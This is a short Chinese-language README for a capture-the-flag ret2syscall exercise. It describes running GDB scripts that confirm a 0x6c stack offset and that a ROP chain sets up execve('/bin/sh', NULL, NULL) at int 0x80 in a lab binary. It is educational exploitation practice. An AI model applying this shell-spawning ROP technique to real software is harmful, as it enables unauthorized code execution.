# ret2syscall GDB 验证脚本

在 `cases/ret2syscall` 目录下运行，并先按 `analysis.md` 获取
`target/rop`、激活项目虚拟环境。

## 1. 生成输入

```bash
python debug/make_inputs.py
```

生成 `/tmp/ret2sys_in.txt`（普通输入）和 `/tmp/ret2sys_payload.bin`
（由 `solve.py` 的 `build_payload()` 构造的完整 ROP 链）。

## 2. 查看偏移

```bash
gdb -q ./target/rop -batch -x debug/check_stack.gdb
```

在 `call gets`（`0x08048e96`）处断下，输出 `ebp - s = 0x6c`。

## 3. 查看 ROP 链执行结果

```bash
gdb -q ./target/rop -batch -x debug/check_flow.gdb
```

在 `main` 的 `ret`（`0x08048ea1`）和 `int 0x80`（`0x08049421`）
处断下，检查：

```text
at int 0x80: eax=0xb ebx=0x80be408 ecx=0x0 edx=0x0
ebx points to: 0x80be408: "/bin/sh"
```

即 `execve("/bin/sh", NULL, NULL)` 的系统调用参数已经就绪。
